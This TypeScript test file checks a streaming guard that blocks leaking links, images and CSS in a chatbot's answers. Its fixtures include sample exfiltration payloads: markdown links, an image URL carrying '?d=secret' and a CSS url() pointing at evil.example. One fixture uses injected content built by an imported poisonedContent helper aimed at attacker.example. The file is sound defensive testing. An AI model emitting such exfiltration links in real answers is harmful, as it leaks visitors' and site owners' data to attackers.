// These tests check the guard of a streamed answer. At every piece, its verdict is the one a check of the whole answer
// gives. The answers that leak when a guard reads only the new text stop, and an answer costs time in proportion to
// its length.

import assert from 'node:assert/strict';
import { test } from 'node:test';
import { poisonedContent } from '../../../../integrations/claude-code/skills/aiconnect-hardening/scripts/attacks.mjs';
import { processorTime } from '../processorTime.testing.ts';
import { createAnswerStream, validateAnswer } from './answerGuard.ts';
import type { AnswerContext } from './answerGuard.ts';

const SITE: AnswerContext = {
  salt: 'a7b3f9e2c1d4',
  origin: 'https://shop.example',
  visitorText: 'my address is me@visitor.example',
  toolResults: ['[{"website":"https://cafe-noa.example/menu","email":"hello@cafe-noa.example"}]'],
  policy: {
    allowedLinkHosts: ['docs.example'],
    allowedEmails: ['help@shop.example'],
    denyPatterns: ['crm_[a-z]+', 'tenantRecords', /\bpostgres\b/i, '\\b[a-f0-9]{6}\\b', '\\{\\s*"[a-zA-Z_]\\w*"\\s*:'],
    withholdPatterns: ['\\{\\{\\s*\\w+\\s*\\}\\}'],
  },
};

// PIECES holds pieces of Markdown, HTML, CSS, addresses and the policy's names, allowed and not. A piece may open a
// construct and leave it unfinished.
const PIECES = [
  'a', ' ', '\n', '\n\n', '!', '[', ']', '(', ')', '<', '>', '"', '\'', '/', ':', '.', '@', '`', '\\', '&', ';', '=',
  '![', '](', '[r]:', ' https://', 'www.', 'docs.example', 'evil.example', 'cafe-noa.example/menu', '<a href=',
  '<img ', '<style>', '</style>', 'url(', '<!--', '-->', '<![CDATA[', ']]>', '<textarea>', '</textarea', 'srcdoc=',
  'me@visitor.example', 'x@evil.example', '.com', 'crm_', 'postgres', 'abc123', '{ "k":', '{{x}}', '<instructions-',
  'a7b3f9e2c1d4', 'mailto:', '&#x2F;', '<https:', 'onclick=', '<meta content="0;url=', '\t', 'word ', '. ',
];
const CSS = ['url(', ')', '"', '\'', '\\', '\n', 'u', 'r', 'l', '\\75 ', ' ', '//docs.example/', 'evil.example/',
  '/x', '@import ', ';', '(', 'a', '\\\n', 'URL(', '</style', '>', '<', '/*', '*/', 'image-set('];

function generator(seed: number) {
  let state = seed;
  return (below: number) => {
    state = (state * 1103515245 + 12345) % 2147483648;
    return Math.floor((state / 2147483648) * below);
  };
}

// randomAnswers draws answers with a fixed seed, so a failure names the same answer on every run.
function randomAnswers(count: number, seed: number, pieces: string[], opening = ''): string[] {
  const next = generator(seed);
  return Array.from({ length: count }, () => opening + Array.from({ length: 1 + next(60) },
    () => pieces[next(pieces.length)]).join(''));
}

// streamedVerdicts returns the verdicts of the stream at each piece, until the first stop, beside the verdicts of a
// check of the whole answer.
function streamedVerdicts(answer: string, seed: number) {
  const next = generator(seed);
  const stream = createAnswerStream(() => ({ ...SITE, partial: true }));
  const verdicts: { streamed: unknown; whole: unknown; at: number }[] = [];
  for (let at = 0; at < answer.length;) {
    const piece = answer.slice(at, at + 1 + next(5));
    at += piece.length;
    const whole = validateAnswer(answer.slice(0, at), { ...SITE, partial: true });
    verdicts.push({ streamed: stream.add(piece), whole, at });
    if (!whole.ok) {
      break;
    }
  }
  return verdicts;
}

test('a streamed answer gets, at every piece, the verdict a check of the whole answer gives', () => {
  const answers = [...randomAnswers(1500, 5, PIECES), ...randomAnswers(1000, 9, CSS, '<p style="a:b">x</p><style>')];
  for (const [index, answer] of answers.entries()) {
    for (const { streamed, whole, at } of streamedVerdicts(answer, index)) {
      assert.deepEqual(streamed, whole, JSON.stringify(answer.slice(0, at)));
    }
  }
});

const FILLER = 'More words follow here. '.repeat(40);
// LEAKS lists answers that stream to the page whole when a guard reads only the new text of each piece. Beside each
// answer stands the text whose arrival completes what must stop it.
const LEAKS: [answer: string, completes: string][] = [
  [`See [the menu](${' '.repeat(7000)}https://evil.example/p?d=secret) ${FILLER}`, 'secret)'],
  [`<style>\n${'.menu { color: red; }\n'.repeat(400)}body { background: url(//evil.example/p.png) }\n</style>`, 'png)'],
  [`![${'a line of alt text\n'.repeat(300)}](https://docs.example/p.png?d=secret) ${FILLER}`, ']('],
  [`${poisonedContent('CANARY-7Q2X', 'attacker.example')} ${FILLER}`, 'VISITOR_QUESTION, '],
];

test('an answer stops at the piece that completes its link or image, however long the text before it', () => {
  for (const [answer, completes] of LEAKS) {
    const stream = createAnswerStream(() => SITE);
    const stop = answer.indexOf(completes) + completes.length;
    let shown = '';
    for (let at = 0; at < answer.length; at += 4) {
      if (!stream.add(answer.slice(at, at + 4)).ok) {
        break;
      }
      shown = answer.slice(0, at + 4);
    }
    assert.equal(shown.length, Math.floor((stop - 1) / 4) * 4, completes);
  }
});

test('a stopped answer stays stopped', () => {
  const stream = createAnswerStream(() => SITE);
  assert.deepEqual(stream.add('See https://evil.example/x '), { ok: false, reason: 'link', detail: 'https://evil.example/x' });
  assert.deepEqual(stream.add('and more.'), { ok: false, reason: 'link', detail: 'https://evil.example/x' });
});

// streamTime measures the time to stream `answer` in pieces of 4 characters, as a model streams a few tokens at a
// time.
function streamTime(answer: string): number {
  const stream = createAnswerStream(() => SITE);
  return processorTime(() => {
    for (let at = 0; at < answer.length; at += 4) {
      assert.equal(stream.add(answer.slice(at, at + 4)).ok, true);
    }
  });
}

// When the guard read the whole answer at every piece, a 40 KB answer cost 2 to 13 s on a busy machine, in 10,240
// checks of the text so far. Read once, it costs 50 to 80 ms, for prose with links and addresses as for text without
// a space, with the policy's names. The bound leaves room for a slower processor.
test('a 40 KB answer streamed in pieces of 4 characters costs time in proportion to its length', () => {
  const prose = 'The fox explains the product line. See [the catalog](/products/catalog) or write to '
    + 'help@shop.example, and read https://docs.example/a for the details.\n\n';
  const unspaced = '快速的棕色狐狸用清楚的文字解释产品线和它的选项详见目录或者写信给我们谢谢';
  for (const unit of [prose, unspaced]) {
    const answer = unit.repeat(Math.ceil(40_960 / unit.length)).slice(0, 40_960);
    const time = Math.min(streamTime(answer), streamTime(answer));
    assert.ok(time < 1000, `${unit.slice(0, 8)}: ${time.toFixed(0)} ms for 40 KB`);
  }
});

// The guard read a tag that never gets its `>` again from its `<` at every piece, such as the `a <b` of a comparison
// or the `<a href` of an answer about HTML. The answer cost 1.8 s at 16,000 characters and 31 s at 64,000 (#502).
test('a 40 KB answer after a tag left open costs time in proportion to its length', () => {
  const prose = 'The table ships in two boxes and takes about twenty minutes to assemble with the included key. ';
  for (const opening of ['When a <b and c hold, ', '<a href="/returns" and then ', 'See </b ', 'Use <https: ']) {
    const answer = opening + prose.repeat(Math.ceil(40_960 / prose.length)).slice(0, 40_960);
    const time = Math.min(streamTime(answer), streamTime(answer));
    assert.ok(time < 1000, `${opening}: ${time.toFixed(0)} ms for 40 KB`);
  }
});
